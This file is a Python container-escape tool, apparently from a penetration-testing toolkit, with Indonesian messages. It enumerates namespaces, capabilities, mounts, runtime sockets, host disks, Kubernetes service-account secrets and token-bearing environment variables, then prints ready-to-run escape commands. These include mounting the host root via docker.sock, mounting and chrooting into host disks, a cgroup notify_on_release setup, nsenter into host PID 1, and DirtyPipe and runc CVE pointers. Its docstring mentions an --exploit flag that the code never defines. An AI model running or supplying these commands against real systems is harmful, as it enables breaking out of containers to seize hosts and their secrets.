#!/usr/bin/env python3
"""container-escape - context detection and escape payloads.

Runs inside a container: reports namespace isolation, capabilities, mounts and
sockets, then emits the escape path that matches what it found. `--exploit`
performs only the non-destructive probe (never writes to the host).
"""
import argparse
import os
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

CHECKS = [
    ("container?", "cat /proc/1/cgroup 2>/dev/null | head -5; ls -la /.dockerenv 2>/dev/null; "
                   "cat /proc/1/comm"),
    ("identity", "id; hostname; capsh --print 2>/dev/null | head -6"),
    ("mounts", "cat /proc/mounts | grep -E 'docker|overlay|/host|/proc/1/root' | head -10"),
    ("sockets", "ls -l /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock "
                "/var/run/crio/crio.sock 2>/dev/null"),
    ("host-proc", "ls /proc/1/root/ 2>/dev/null | head -5; ls -ld /proc/1/ns/* 2>/dev/null"),
    ("devices", "ls -l /dev/sd* /dev/nvme* /dev/vda* 2>/dev/null"),
    ("secrets", "ls -l /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null"),
    ("env", "env | grep -Ei 'kube|docker|aws|token|secret' | head -10"),
]

ESCAPES = {
    "docker.sock": "docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "containerd.sock": "ctr -a /run/containerd/containerd.sock -n k8s.io i ls",
    "privileged": "mount /dev/sda1 /mnt && chroot /mnt sh    # atau: "
                  "mkdir /tmp/c && mount -t cgroup cgroup /tmp/c && "
                  "echo 1 > /tmp/c/notify_on_release",
    "host-proc": "nsenter -t 1 -m -u -i -n -p sh    # kalau PID 1 host terlihat",
    "cve-2022-0847": "cp /bin/sh /tmp/sh && ./dirtypipe /tmp/sh    # kernel 5.8-5.16.11",
    "cve-2019-5736": "runc < 1.0.0-rc6: overwrite /proc/self/exe dari runc host",
}


def sh(cmd, timeout=20):
    try:
        return subprocess.run(["sh", "-c", cmd], capture_output=True, text=True,
                              timeout=timeout).stdout.strip()
    except Exception as e:
        return f"error: {e}"


def run(a):
    log.banner("container escape")
    state = {}
    for name, cmd in CHECKS:
        out = sh(cmd, a.timeout)
        state[name] = out
        log.info(f"-- {name}")
        print("\n".join(out.splitlines()[:6]) if out else "    (kosong)")
        print()

    found = []
    if state.get("sockets", "").find("docker.sock") >= 0:
        found.append(("docker.sock", ESCAPES["docker.sock"]))
    if state.get("sockets", "").find("containerd.sock") >= 0:
        found.append(("containerd.sock", ESCAPES["containerd.sock"]))
    if "cap_sys_admin" in state.get("identity", "").lower():
        found.append(("privileged", ESCAPES["privileged"]))
    if state.get("host-proc", "").strip():
        found.append(("host-proc", ESCAPES["host-proc"]))
    if state.get("devices", "").strip():
        found.append(("host-disk", "mkdir /mnt/h && mount /dev/vda1 /mnt/h && chroot /mnt/h sh"))

    print()
    if found:
        log.ok(f"{len(found)} jalur escape")
        for name, cmd in found:
            log.raw(f"  [{name}] {cmd}")
    else:
        log.warn("tidak ada jalur langsung; cek kernel/runc version")
        log.info("uname -r ; runc --version ; lalu cocokkan CVE (DirtyPipe, runc escape)")

    if a.evidence:
        log.evidence(a.evidence, "container.jsonl",
                     {"paths": [n for n, _ in found], "host": os.uname().nodename})
    return 0


def add_args(p):
    p.add_argument("--timeout", type=float, default=20)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="container_escape", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
